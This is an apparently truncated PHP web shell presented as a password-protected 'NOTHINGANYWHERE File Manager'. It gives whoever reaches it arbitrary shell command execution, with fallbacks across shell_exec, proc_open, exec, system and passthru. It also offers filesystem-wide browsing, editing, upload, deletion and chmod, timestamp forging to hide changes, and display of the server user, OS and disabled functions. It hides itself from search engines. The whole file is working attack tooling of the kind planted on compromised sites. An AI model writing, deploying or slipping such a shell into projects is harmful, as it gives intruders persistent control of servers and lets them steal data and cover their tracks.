rG0IHU9Lv10115lUd53m+XgRNVbFmYlJeLWkE2NJnrsbtbHgBwgBT6e0bvSaJueYJmDxPJoTzXX7qVWiT4wsBv8ra796RI/kOQPDRDtX3PPl4fMn7ceqAHfANML/R0MDkdNciyiQicaOVGtojWVFlHtd8Dhyq336/LD91zmLn4C7qrz5HmGIplKkeLIAfBmwDGuPq4XDc23L03j1XV+CdxzFyJxB/XcajpjxVPM7oOU7nxGhziaRHKnOxG8KF3KY6bU1D+X7h+IferJmJIpG44GcxPy8wDYbOg/M1Giu+ytYQjM1Y6F0Mc31lKNZYynOlxSJfB88KksPSypQ7hYHgWlKHXi6rDkBSKP9B4n5fpqX+99aBA+nsCpCwPdHd4l9cyk39rtqwNxbqiCahJmWZcz5+mrUaU1m02OgPEbbb0Qho6jFVv1379l2nvBsKiXcQdHD/ympDuIy2mJVFOjb3rvHO7B+nesdZ1q1MO/DsvL+5Qo6JsvcQxHcFfwbLCTJWw==';
const GATE_B64 = 'eNqVVl1vrDYQfc+voEGRwhVsbT52F6NKVStVug996VWfqvtgbMO6AYyMSTZF+9875iPLbtIkDRJhbHaYOXPmjG+IVsoMTFVKBx07iFoQTvVDFgR5SVyUwyXAYFRz4uIYrt1shrAtEMcY7Eo2grgRgms7m7CdxBGOONjmaIhbxAUWOVhc1sTNMWV5NFnwairSbVqASRkjrgjjPIkmCzZ5wXZpbEOiEESB0jBNTzdfhlwdg07+I5uS5EpzoQNYyWqqS9kQlLWUc7uHTje54s9DLZvgIGR5MAQj9HjILhc6WOGyayv6TEoteQZPTATSiLojTDRG6BeX4b49OhhuWU7ZQ6lV33CiKZe0Ckr7H16/F1Ul20441DgJunOQr8uc3ofh1t8l/j7yNxh5vtG06Vqq4QfONrnz/Eeq7y34XjYWhUw2IOhlhWog0rg9/og3WyegbVuJoHvuIEL/F8D84XfKvo3mb/Cmf/tNlEo4f3699b/a6P0/VK6M8jv4YtAJLYvTzQYQG1rVSSNVQ7SoqJGPInuS3BwsKHcA5zGYzBjZhBcIIojDiRDcwsTiMBXA5t53JESX0FhCUH2GBscJF6XvFuMfitYwLBBYjnmzX4LhO52qJHfcJI2iqMjG4h8oV08EOaENJrXBuAihJFOPQhcVbB0k56I52TRJLgqlxTlbmoPH3ggAGuABaG9vM6NaYE4lCkPC8C7TIzns08KT9/NKkU1rlcycC/D4otQeIG9MNSx8KypxzGgly+aSb3YdOkQLNkYMjOjrJitpS/CuXagOrDdG1cQWIzPiaILR0+zjtJFs+IjXU4F3ETiYEx2fX4O/QzGK6XW18eeqHaaYYuG7OIQr8cbsoHjIob1RNk5H1uUwxZLszrGMzyr/G1AICmmIrReVzUu35pViDycLqJMPF4tjy1iNEGRkqY3speU3YTLtP00L28RW3gAeAZSJWZIHG/j05BmWmivnM/yWM7Yz1v1qCz71azq3ay+DWjXKehb+r6oBQGnnvyxNhRspAiytSd+2QjPaieuQQgjopqK5qN6OZibDOSCXYxYztoICg4+LzBOETrJpe/OXeW7FTy3tuieo8Hd/tWjj+z6shGGGMd6tRAE5OHrFS5y8RaUJp3FSeFd8wlfqcdaD8D1V/BBi1ZtxUDWqAbwt1JMQzF8fPTsbnHT+WVxGewKHkLFzDqqCt4cZXJqmOY3nFwrF+m5Yu1vT4UKx7BVZvZpmHU5gSPUA1zXH1kp8HlfxdgW6hcvB2zf7dR6d7+P7X/0qYlbQ0HfZlua7F+jdMMYMhxPu0DNjyf/3RDoPoYz1ugO/rZKjFq1gkk0nDABlE0LOPC0idJqQIgcr88NnEik4z1Pf5buc7/fe8vuxXMGj7GReiWFhR3hF0bF282agigJCIrFtwk3dlcNKA/BFUWzM+G0RzaOYbXGSrGsw8yBEFwSHA8+bzbHu5Y1tr2XgBU8ahgNtnp8OQovTplFGrGO0g3KJcQp6fx7eo/1Gg3qvp8o6AnSlffZE513L1iZ6rb+7E1NcvC+qC56phRO9Omjs31GKdyTHuxbrcNERbOEENicfqolVyCDXgj6Q8Q74VKebn2sBp8D71alpD1F7w3TQWo6PNpswmm/L5FrNKsuvzwnyqg5Av9NLAK0WhdBdoAXvmeCQynzCs6Y3fBlW+mf18AdZt0ob2hjw8S+JTkLW';

function syn_rand($n)
{
    if (function_exists('random_bytes')) {
        return random_bytes($n);
    }
    if (function_exists('openssl_random_pseudo_bytes')) {
        $b = @openssl_random_pseudo_bytes($n);
        if (is_string($b) && strlen($b) === $n) {
            return $b;
        }
    }
    $b = '';
    while (strlen($b) < $n) {
        $b .= pack('N', mt_rand(0, 2147483647));
    }
    return substr($b, 0, $n);
}

function syn_eq($a, $b)
{
    $a = (string)$a;
    $b = (string)$b;
    if (function_exists('hash_equals')) {
        return hash_equals($a, $b);
    }
    if (strlen($a) !== strlen($b)) {
        return false;
    }
    $d = 0;
    $len = strlen($a);
    for ($i = 0; $i < $len; $i++) {
        $d |= ord($a[$i]) ^ ord($b[$i]);
    }
    return $d === 0;
}

function syn_verify($pw, $hash)
{
    if (function_exists('password_verify')) {
        return (bool)@password_verify($pw, $hash);
    }
    if (!function_exists('crypt')) {
        return false;
    }
    $c = @crypt($pw, $hash);
    return is_string($c) && syn_eq($c, $hash);
}

function h($s)
{
    return htmlspecialchars((string)$s, ENT_QUOTES | ENT_SUBSTITUTE, 'UTF-8');
}

function hs($b)
{
    $b = (float)$b;
    $u = ['B', 'KB', 'MB', 'GB', 'TB', 'PB'];
    $i = 0;
    while ($b >= 1024 && $i < count($u) - 1) {
        $b /= 1024;
        $i++;
    }
    return ($i === 0 ? (string)(int)$b : number_format($b, $b < 10 ? 2 : 1)) . ' ' . $u[$i];
}

function norm($p)
{
    if ($p === '') {
        return '';
    }
    $p = str_replace('\\', '/', $p);
    $r = @realpath($p);
    if ($r !== false) {
        return rtrim(str_replace('\\', '/', $r), '/') ?: '/';
    }
    return rtrim($p, '/') ?: '/';
}

function is_bin($f)
{
    $fh = @fopen($f, 'rb');
    if (!$fh) {
        return true;
    }
    $chunk = (string)@fread($fh, 4096);
    @fclose($fh);
    return strpos($chunk, "\0") !== false;
}

function rmrf($p)
{
    if (is_link($p) || is_file($p)) {
        return @unlink($p);
    }
    if (!is_dir($p)) {
        return false;
    }
    $ok = true;
    $items = @scandir($p);
    if ($items === false) {
        return false;
    }
    foreach ($items as $i) {
        if ($i === '.' || $i === '..') {
            continue;
        }
        $ok = rmrf($p . '/' . $i) && $ok;
    }
    return @rmdir($p) && $ok;
}

function cmd($c, $cwd)
{
    $full = 'cd ' . escapeshellarg($cwd) . ' && ' . $c . ' 2>&1';
    if (function_exists('shell_exec')) {
        $o = @shell_exec($full);
        if ($o !== null) {
            return (string)$o;
        }
    }
    if (function_exists('proc_open')) {
        $spec = [0 => ['pipe', 'r'], 1 => ['pipe', 'w'], 2 => ['pipe', 'w']];
        $pp = [];
        $p = @proc_open($full, $spec, $pp);
        if (is_resource($p)) {
            @fclose($pp[0]);
            $o = (string)@stream_get_contents($pp[1]);
            $e = (string)@stream_get_contents($pp[2]);
            @fclose($pp[1]);
            @fclose($pp[2]);
            @proc_close($p);
            return $o . $e;
        }
    }
    if (function_exists('exec')) {
        $o = [];
        @exec($full, $o);
        return $o ? implode("\n", $o) : '';
    }
    if (function_exists('system')) {
        ob_start();
        @system($full);
        return (string)ob_get_clean();
    }
    if (function_exists('passthru')) {
        ob_start();
        @passthru($full);
        return (string)ob_get_clean();
    }
    return '[exec blocked: shell_exec / proc_open / exec / system / passthru unavailable]';
}

function uname_s()
{
    if (function_exists('php_uname')) {
        return (string)@php_uname();
    }
    return PHP_OS . ' / ' . (string)@gethostname();
}

function whoami_s()
{
    if (function_exists('get_current_user')) {
        $u = @get_current_user();
        if ($u) {
            return (string)$u;
        }
    }
    if (function_exists('posix_geteuid') && function_exists('posix_getpwuid')) {
        $p = @posix_getpwuid(@posix_geteuid());
        if (is_array($p) && isset($p['name'])) {
            return (string)$p['name'];
        }
    }
    foreach (array('USER', 'LOGNAME', 'USERNAME') as $k) {
        $ev = getenv($k);
        if (!empty($_SERVER[$k]) || !empty($ev)) {
            return (string)(!empty($_SERVER[$k]) ? $_SERVER[$k] : $ev);
        }
    }
    return 'unknown';
}

$https = (!empty($_SERVER['HTTPS']) && strtolower((string)$_SERVER['HTTPS']) !== 'off')
    || (isset($_SERVER['SERVER_PORT']) ? (int)$_SERVER['SERVER_PORT'] : 0) === 443;

if (session_status() !== PHP_SESSION_ACTIVE) {
    @ini_set('session.use_strict_mode', '1');
    @ini_set('session.use_only_cookies', '1');
    @ini_set('session.cookie_httponly', '1');
    if (PHP_VERSION_ID >= 70300) {
        session_set_cookie_params([
            'lifetime' => 0,
            'path'     => '/',
            'httponly' => true,
            'secure'   => $https,
            'samesite' => 'Lax',
        ]);
    } else {
        session_set_cookie_params(0, '/; samesite=Lax', '', $https, true);
    }
    session_name('syn_sid');
    @session_start();
}

if (empty($_SESSION['csrf'])) {
    $_SESSION['csrf'] = bin2hex(syn_rand(20));
}
$csrf = $_SESSION['csrf'];

function csrf_ok()
{
    return isset($_POST['_t']) && is_string($_POST['_t'])
        && isset($_SESSION['csrf']) && syn_eq($_SESSION['csrf'], $_POST['_t']);
}

function puas()
{
    return hash('sha256', (isset($_SERVER['HTTP_USER_AGENT']) ? $_SERVER['HTTP_USER_AGENT'] : '') . '|' . (isset($_SERVER['REMOTE_ADDR']) ? $_SERVER['REMOTE_ADDR'] : ''));
}

function logged_in()
{
    return !empty($_SESSION['syn_ok']) && (isset($_SESSION['syn_fp']) ? $_SESSION['syn_fp'] : '') === puas();
}

function logout()
{
    $_SESSION = [];
    if (ini_get('session.use_cookies')) {
        $p = session_get_cookie_params();
        @setcookie(session_name(), '', time() - 42000, $p['path'], $p['domain'], (bool)$p['secure'], (bool)$p['httponly']);
    }
    @session_destroy();
}

if (isset($_GET['out'])) {
    logout();
    @header('Location: ' . strtok((isset($_SERVER['REQUEST_URI']) ? $_SERVER['REQUEST_URI'] : '?'), '?'));
    echo 'logout';
    exit;
}

$login_err = '';
if (!logged_in() && $_SERVER['REQUEST_METHOD'] === 'POST' && isset($_POST['pass'])) {
    if (empty($_SESSION['try'])) {
        $_SESSION['try'] = 0;
    }
    $_SESSION['try']++;
    if ($_SESSION['try'] > 8) {
        sleep(2);
    }
    if (syn_verify((string)$_POST['pass'], SYN_PASS)) {
        $_SESSION['syn_ok'] = true;
        $_SESSION['syn_fp'] = puas();
        $_SESSION['try'] = 0;
        @session_regenerate_id(true);
        @header('Location: ' . strtok((isset($_SERVER['REQUEST_URI']) ? $_SERVER['REQUEST_URI'] : '?'), '?'));
        echo 'ok';
        exit;
    }
    $login_err = 'Wrong password.';
    usleep(400000);
}

$need_gate = !logged_in();

function gate_css()
{
    return gzuncompress(base64_decode(GATE_B64));
}

function gate_page($msg)
{
    $title = 'NOTHINGANYWHERE';
    $sub   = 'File Manager / Access';
    $icon  = '<img src="' . ICON . '" width="61" height="61" alt="NOTHINGANYWHERE">';
    @header('Content-Type: text/html; charset=utf-8');
    @header('X-Frame-Options: DENY');
    @header('X-Robots-Tag: noindex, nofollow');
    echo '<!DOCTYPE html><html lang="en"><head><meta charset="utf-8">'
        . '<meta name="viewport" content="width=device-width,initial-scale=1">'
        . '<meta name="robots" content="noindex,nofollow"><meta name="color-scheme" content="dark">'
        . '<link rel="icon" type="image/png" href="' . ICON . '"><title>' . h($title) . '</title><style>' . gate_css() . '</style></head><body><div class="box">'
        . '<div class="ttl"><div class="ic">' . $icon . '</div><div><b>' . h($title) . '</b><span>' . h($sub) . '</span></div></div>';

    echo '<form method="post" autocomplete="off">'
        . '<label for="mc-password">Password</label><input id="mc-password" type="password" name="pass" placeholder="Enter password" required autofocus>'
        . '<button type="submit">Sign in</button></form>';

    if ($msg !== '') {
        echo '<div class="msg">' . h($msg) . '</div>';
    }
    echo '<div class="note">NOTHINGANYWHERE &middot; File Manager</div>';
    echo '</div></body></html>';
}

if ($need_gate) {
    gate_page($login_err);
    exit;
}

$base = norm((string)(isset($_SERVER['DOCUMENT_ROOT']) ? $_SERVER['DOCUMENT_ROOT'] : getcwd()));
$dir  = isset($_REQUEST['p']) ? norm((string)$_REQUEST['p']) : norm((string)getcwd());
if ($dir === '' || !@is_dir($dir)) {
    $dir = norm((string)getcwd());
}
if (!@is_readable($dir)) {
    $dir = $base;
}
$flash = '';
$flash_err = '';

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    if (!csrf_ok()) {
        $flash_err = 'Invalid CSRF token. Reload the page.';
    } else {
        $a = (string)(isset($_POST['a']) ? $_POST['a'] : '');
        $t = (string)(isset($_POST['target']) ? $_POST['target'] : '');
        if ($a === 'save') {
            $code = (string)(isset($_POST['data']) ? $_POST['data'] : '');
            if ($t !== '' && @file_put_contents($t, $code, LOCK_EX) !== false) {
                $flash = 'Saved: ' . $t;
            } else {
                $flash_err = 'Save failed (check permissions): ' . $t;
            }
        } elseif ($a === 'mkfile') {
            $n = trim((string)(isset($_POST['name']) ? $_POST['name'] : ''));
            if ($n === '') {
                $flash_err = 'File name is empty.';
            } elseif (@file_put_contents($dir . '/' . $n, '') !== false) {
                $flash = 'File created: ' . $n;
            } else {
                $flash_err = 'Create file failed: ' . $n;
            }
        } elseif ($a === 'mkdir') {
            $n = trim((string)(isset($_POST['name']) ? $_POST['name'] : ''));
            if ($n === '') {
                $flash_err = 'Folder name is empty.';
            } elseif (@mkdir($dir . '/' . $n, 0755)) {
                $flash = 'Folder created: ' . $n;
            } else {
                $flash_err = 'Create folder failed: ' . $n;
            }
        } elseif ($a === 'rename') {
            $n = trim((string)(isset($_POST['name']) ? $_POST['name'] : ''));
            if ($t === '' || $n === '') {
                $flash_err = 'Target / new name is empty.';
            } elseif (@rename($t, $dir . '/' . $n)) {
                $flash = 'Renamed -> ' . $n;
            } else {
                $flash_err = 'Rename failed: ' . $t;
            }
        } elseif ($a === 'chmod') {
            $m = (string)(isset($_POST['mode']) ? $_POST['mode'] : '');
            $m = preg_replace('/[^0-7]/', '', $m) ?: '';
            if ($t === '' || $m === '') {
                $flash_err = 'Invalid mode.';
            } elseif (@chmod($t, (int)octdec($m))) {
                $flash = 'chmod ' . $m . ' -> ' . basename($t);
            } else {
                $flash_err = 'chmod failed: ' . $t;
            }
        } elseif ($a === 'touch') {
            $ts = strtotime((string)(isset($_POST['ts']) ? $_POST['ts'] : ''));
            if ($t === '' || $ts === false) {
                $flash_err = 'Invalid date format.';
            } elseif (@touch($t, $ts)) {
                $flash = 'Date changed -> ' . basename($t);
            } else {
                $flash_err = 'Change date failed: ' . $t;
            }
        } elseif ($a === 'del') {
            if ($t === '' || $t === '/' || rtrim($t, '/') === rtrim($base, '/')) {
                $flash_err = 'Target not allowed.';
            } elseif (rmrf($t)) {
                $flash = 'Deleted: ' . $t;
            } else {
                $flash_err = 'Delete failed: ' . $t;
            }
        } elseif ($a === 'up') {
            $ok = 0;
            $fail = [];
            if (!empty($_FILES['files']) && is_array(isset($_FILES['files']['name']) ? $_FILES['files']['name'] : null)) {
                $n = count($_FILES['files']['name']);
                for ($i = 0; $i < $n; $i++) {
                    if ((isset($_FILES['files']['error'][$i]) ? $_FILES['files']['error'][$i] : 1) !== UPLOAD_ERR_OK) {
                        $fail[] = (string)$_FILES['files']['name'][$i];
                        continue;
                    }
                    $name = basename((string)$_FILES['files']['name'][$i]);
                    if (@move_uploaded_file($_FILES['files']['tmp_name'][$i], $dir . '/' . $name)) {
                        $ok++;
                    } else {
                        $fail[] = $name;
                    }
                }
            }
            $flash = 'Uploaded: ' . $ok;
            if ($fail) {
                $flash_err = 'Failed: ' . implode(', ', $fail);
            }
        }
        if ($flash !== '' || $flash_err !== '') {
            $_SESSION['fl'] = [$flash, $flash_err];
            @header('Location: ?p=' . rawurlencode($dir));
            echo 'redirect';
            exit;
        }
    }
}

if (!empty($_SESSION['fl'])) {
    list($flash, $flash_err) = $_SESSION['fl'];
    unset($_SESSION['fl']);
}

if (isset($_GET['dl'])) {
    $f = norm((string)$_GET['dl']);
    if (is_file($f) && @is_readable($f)) {
        @header('Content-Type: application/octet-stream');
        @header('Content-Disposition: attachment; filename="' . basename($f) . '"');
        @header('Content-Length: ' . (string)@filesize($f));
        @header('X-Content-Type-Options: nosniff');
        @readfile($f);
        exit;
    }
    $flash_err = 'File cannot be downloaded.';
}

$cmd_out = '';
if ($_SERVER['REQUEST_METHOD'] === 'POST' && csrf_ok() && (string)(isset($_POST['a']) ? $_POST['a'] : '') === 'exec') {
    $cmd_out = cmd((string)(isset($_POST['cmd']) ? $_POST['cmd'] : ''), $dir);
}

$edit_file = isset($_GET['e']) ? norm((string)$_GET['e']) : '';
$edit_data = null;
if ($edit_file !== '' && is_file($edit_file)) {
    if (!@is_readable($edit_file)) {
        $flash_err = 'File is not readable.';
    } elseif (is_bin($edit_file)) {
        $flash_err = 'Binary file — use download.';
    } elseif (@filesize($edit_file) > 3 * 1024 * 1024) {
        $flash_err = 'File > 3 MB — use download.';
    } else {
        $edit_data = (string)@file_get_contents($edit_file);
    }
}

$rows = [];
$items = @scandir($dir);
if ($items === false) {
    $items = [];
}
foreach ($items as $i) {
    if ($i === '.' || $i === '..') {
        continue;
    }
    $p = $dir . '/' . $i;
    $st = @stat($p);
    $rows[] = [
        'n' => $i,
        'p' => str_replace('\\', '/', $p),
        'd' => @is_dir($p),
        's' => $st ? (int)$st['size'] : 0,
        'm' => $st ? (int)$st['mtime'] : 0,
        'o' => $st ? (int)$st['uid'] : 0,
        'w' => @is_writable($p),
        'r' => @is_readable($p),
    ];
}
usort($rows, static function ($a, $b) {
    if ($a['d'] !== $b['d']) {
        return $a['d'] ? -1 : 1;
    }
    return strcasecmp($a['n'], $b['n']);
});

$df = @disk_free_space($dir);
$dt = @disk_total_space($dir);
$parent = dirname($dir);
$crumbs = [];
$acc = '';
foreach (explode('/', $dir) as $seg) {
    if ($seg === '') {
        continue;
    }
    $acc .= '/' . $seg;
    $crumbs[] = [$seg, $acc];
}

@header('Content-Type: text/html; charset=utf-8');
@header('X-Frame-Options: DENY');
@header('X-Content-Type-Options: nosniff');
@header('X-Robots-Tag: noindex, nofollow');
@header('Referrer-Policy: no-referrer');
?>
<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<meta name="robots" content="noindex,nofollow">
<meta name="color-scheme" content="dark">
<link rel="icon" type="image/png" href="<?= ICON ?>">
<title>NOTHINGANYWHERE — <?= h(basename($dir) ?: '/') ?></title>
<style><?= gzuncompress(base64_decode(CSS_B64)) ?></style>
</head>
<body>
<div class="wrap">

  <div class="top">
    <div class="logo"><img src="<?= ICON ?>" width="42" height="42" alt="NOTHINGANYWHERE"></div>
    <div class="brand"><b>NOTHINGANYWHERE</b><span>File Manager</span></div>
    <div class="sp"></div>
    <a class="btn gh" href="?p=<?= h(rawurlencode($base)) ?>">
      <svg viewBox="0 0 24 24"><path d="M3 11l9-8 9 8"/><path d="M5 10v10h14V10"/></svg> docroot</a>
    <a class="btn gh" href="?p=<?= h(rawurlencode(dirname(__FILE__))) ?>">
      <svg viewBox="0 0 24 24"><path d="M4 6h16v12H4z"/><path d="M8 3v3M16 3v3"/></svg> script dir</a>
    <a class="btn gh" href="?out=1">
      <svg viewBox="0 0 24 24"><path d="M15 4h4v16h-4"/><path d="M11 8l4 4-4 4"/><path d="M3 12h12"/></svg> logout</a>
  </div>

  <div class="info">
    <span><i>user</i> <b><?= h(whoami_s()) ?></b></span>
    <span><i>php</i> <b><?= h(PHP_VERSION) ?></b></span>
    <span><i>sapi</i> <b><?= h(PHP_SAPI) ?></b></span>
    <span><i>os</i> <b><?= h(uname_s()) ?></b></span>
    <span><i>disk</i> <b><?= $df !== false ? h(hs($df)) . ' free' : 'n/a' ?><?= $dt !== false ? ' / ' . h(hs($dt)) : '' ?></b></span>
    <span><i>disable_functions</i> <b><?= h(($d = (string)@ini_get('disable_functions')) !== '' ? $d : 'none') ?></b></span>
  </div>

  <div class="card quick-tools" role="region" aria-label="Upload, create file and folder, and command">
    <div class="quick-tool quick-tool-upload">
      <div class="ct"><b>upload</b><span class="muted">max <?= h((string)@ini_get('upload_max_filesize')) ?></span></div>
      <form method="post" enctype="multipart/form-data" class="row">
      <input type="hidden" name="_t" value="<?= h($csrf) ?>">
      <input type="hidden" name="a" value="up">
      <input type="file" name="files[]" multiple required style="flex:1">
      <button class="btn" type="submit">Upload</button>
    </form>
    </div>
    <div class="quick-tool quick-tool-command">
      <div class="ct"><b>command</b><span class="muted">cwd: <?= h($dir) ?></span></div>
      <form method="post" class="row">
      <input type="hidden" name="_t" value="<?= h($csrf) ?>">
      <input type="hidden" name="a" value="exec">
      <input type="hidden" name="p" value="<?= h($dir) ?>">
      <input type="text" name="cmd" placeholder="ls -la / id / uname -a" autocomplete="off" required>
      <button class="btn" type="submit">Run</button>
    </form>
      <?php if ($cmd_out !== ''): ?>
      <pre style="margin-top:10px"><?= h($cmd_out) ?></pre>
    <?php endif; ?>
    </div>
    <div class="quick-tool quick-tool-create">
      <div class="ct"><b>create file</b></div>
      <form method="post" class="row" style="margin-bottom:7px">
      <input type="hidden" name="_t" value="<?= h($csrf) ?>">
      <input type="hidden" name="a" value="mkfile">
      <input type="text" name="name" placeholder="new file name" required>
      <button class="btn gh" type="submit">File</button>
    </form>
    </div>
    <div class="quick-tool quick-tool-create">
      <div class="ct"><b>create folder</b></div>
      <form method="post" class="row">
      <input type="hidden" name="_t" value="<?= h($csrf) ?>">
      <input type="hidden" name="a" value="mkdir">
      <input type="text" name="name" placeholder="new folder name" required>
      <button class="btn gh" type="submit">Folder</button>
    </form>
    </div>
  </div>

  <div class="crumbs">
    <a href="?p=<?= h(rawurlencode('/')) ?>">/</a>
    <?php foreach ($crumbs as $c): $nm = $c[0]; $acc = $c[1]; ?>
      <span class="sep">›</span><a href="?p=<?= h(rawurlencode($acc)) ?>"><?= h($nm) ?></a>
    <?php endforeach; ?>
  </div>

  <?php if ($flash !== ''): ?><div class="fl ok"><?= h($flash) ?></div><?php endif; ?>
  <?php if ($flash_err !== ''): ?><div class="fl no"><?= h($flash_err) ?></div><?php endif; ?>

  <div class="card">
    <div class="ct"><b>directory contents</b><span class="muted"><?= count($rows) ?> item</span></div>
    <div class="table-scroll" role="region" aria-label="File and folder list" tabindex="0">
    <table>
      <tr><th>Name</th><th>Size</th><th>Perm</th><th>Owner</th><th>Modified</th><th style="text-align:right">Actions</th></tr>
      <?php if ($dir !== '/'): ?>
      <tr><td colspan="6"><a class="fn" href="?p=<?= h(rawurlencode($parent)) ?>">
        <svg viewBox="0 0 24 24" style="width:14px;height:14px;stroke:#dfc794;fill:none;stroke-width:2"><path d="M12 19V5M5 12l7-7 7 7"/></svg>..</a></td></tr>
      <?php endif; ?>
      <?php foreach ($rows as $r):
          $isDir = $r['d'];
          $cls = $isDir ? 'dir' : (strpos($r['n'], '.') === 0 ? 'hid' : 'file');
          $perm = substr(sprintf('%o', @fileperms($r['p'])), -4);
          $ic = $isDir
              ? '<svg viewBox="0 0 24 24"><path d="M3 7h6l2 2h10v10H3z"/></svg>'
              : '<svg viewBox="0 0 24 24"><path d="M6 3h8l5 5v13H6z"/><path d="M14 3v5h5"/></svg>';
      ?>
      <tr class="<?= $cls ?>">
        <td><a class="fn" href="<?= $isDir
              ? '?p=' . h(rawurlencode($r['p']))
              : '?p=' . h(rawurlencode($dir)) . '&e=' . h(rawurlencode($r['p'])) ?>"><?= $ic ?><span><?= h($r['n']) ?></span></a></td>
        <td class="meta"><?= $isDir ? '—' : h(hs($r['s'])) ?></td>
        <td class="perm <?= $r['w'] ? '' : 'ro' ?>"><?= h($perm) ?></td>
        <td class="meta"><?= h((string)$r['o']) ?></td>
        <td class="meta"><?= $r['m'] ? h(date('Y-m-d H:i', $r['m'])) : '—' ?></td>
        <td>
          <div class="acts">
            <?php if (!$isDir): ?>
            <a class="icobtn" title="download" href="?dl=<?= h(rawurlencode($r['p'])) ?>">
              <svg viewBox="0 0 24 24"><path d="M12 3v12M7 11l5 5 5-5"/><path d="M4 21h16"/></svg></a>
            <a class="icobtn" title="edit" href="?p=<?= h(rawurlencode($dir)) ?>&e=<?= h(rawurlencode($r['p'])) ?>">
              <svg viewBox="0 0 24 24"><path d="M4 20h4l10-10-4-4L4 16z"/><path d="M14 4l4 4"/></svg></a>
            <?php endif; ?>
            <button class="icobtn" title="rename" data-rn="<?= h($r['n']) ?>" data-t="<?= h($r['p']) ?>">
              <svg viewBox="0 0 24 24"><path d="M4 7h9M4 17h16"/><path d="M15 4l5 5-5 5"/></svg></button>
            <button class="icobtn" title="chmod" data-cm="<?= h($perm) ?>" data-t="<?= h($r['p']) ?>">
              <svg viewBox="0 0 24 24"><circle cx="8" cy="12" r="2"/><circle cx="16" cy="12" r="2"/><path d="M3 6h18M3 18h18"/></svg></button>
            <button class="icobtn" title="change date" data-tm="<?= h($r['m'] ? date('Y-m-d H:i:s', $r['m']) : '') ?>" data-t="<?= h($r['p']) ?>">
              <svg viewBox="0 0 24 24"><circle cx="12" cy="12" r="9"/><path d="M12 7.5v5l3.5 2"/></svg></button>
            <button class="icobtn dg" title="delete" data-dl="<?= h($r['p']) ?>">
              <svg viewBox="0 0 24 24"><path d="M4 7h16M9 7V4h6v3M6 7l1 13h10l1-13"/></svg></button>
          </div>
        </td>
      </tr>
      <?php endforeach; ?>
      <?php if (!$rows): ?>
      <tr><td colspan="6" class="muted" style="padding:16px">empty folder</td></tr>
      <?php endif; ?>
    </table>
    </div>
  </div>

  <?php if ($edit_file !== '' && $edit_data !== null): ?>
  <div class="card">
    <div class="ct"><b>edit</b><span class="muted"><?= h($edit_file) ?> · <?= h(hs(strlen($edit_data))) ?></span></div>
    <form method="post">
      <input type="hidden" name="_t" value="<?= h($csrf) ?>">
      <input type="hidden" name="a" value="save">
      <input type="hidden" name="target" value="<?= h($edit_file) ?>">
      <input type="hidden" name="p" value="<?= h($dir) ?>">
      <textarea name="data" spellcheck="false" wrap="off"><?= h($edit_data) ?></textarea>
      <div class="row" style="margin-top:9px">
        <button class="btn" type="submit">Save</button>
        <a class="btn gh" href="?p=<?= h(rawurlencode($dir)) ?>">Cancel</a>
      </div>
    </form>
  </div>
  <?php endif; ?>

  <div class="foot">
    <span><?= h($dir) ?></span><span class="dot"></span>
    <span><?= $df !== false ? h(hs($df)) . ' available' : 'disk n/a' ?></span><span class="dot"></span>
    <span>session active</span>
  </div>
</div>

<script>
(function(){
  var T = document.querySelector('input[name=_t]').value;
  var P = <?= json_encode($dir, JSON_UNESCAPED_SLASHES) ?>;

  function post(fields){
    var f = document.createElement('form');
    f.method = 'post'; f.style.display = 'none';
    fields._t = T; fields.p = P;
    for (var k in fields) {
      var i = document.createElement('input');
      i.type = 'hidden'; i.name = k; i.value = fields[k];
      f.appendChild(i);
    }
    document.body.appendChild(f); f.submit();
  }

  document.addEventListener('click', function(ev){
    var el = ev.target.closest('[data-rn],[data-cm],[data-dl],[data-tm]');
    if (!el) return;
    ev.preventDefault();

    if (el.dataset.dl !== undefined) {
      if (!confirm('Delete permanently:\n' + el.dataset.dl)) return;
      post({a:'del', target: el.dataset.dl});
      return;
    }
    if (el.dataset.rn !== undefined) {
      var n = prompt('New name for "' + el.dataset.rn + '":', el.dataset.rn);
      if (n === null || n.trim() === '' || n === el.dataset.rn) return;
      post({a:'rename', target: el.dataset.t, name: n.trim()});
      return;
    }
    if (el.dataset.tm !== undefined) {
      var v = prompt('Date/time for\n' + el.dataset.t + '\nFormat Y-m-d H:i[:s]:', el.dataset.tm || '');
      if (v === null || v.trim() === '') return;
      post({a:'touch', target: el.dataset.t, ts: v.trim()});
      return;
    }
    if (el.dataset.cm !== undefined) {
      var m = prompt('chmod (octal) for\n' + el.dataset.t + ':', el.dataset.cm || '0644');
      if (m === null || !/^[0-7]{3,4}$/.test(m.trim())) return;
      post({a:'chmod', target: el.dataset.t, mode: m.trim()});
      return;
    }
  });

  document.addEventListener('keydown', function(e){
    if ((e.ctrlKey || e.metaKey) && e.key === 's') {
      var ta = document.querySelector('textarea[name=data]');
      if (ta) { e.preventDefault(); ta.form.submit(); }
    }
  });
})();
</script>
</body>
</html>
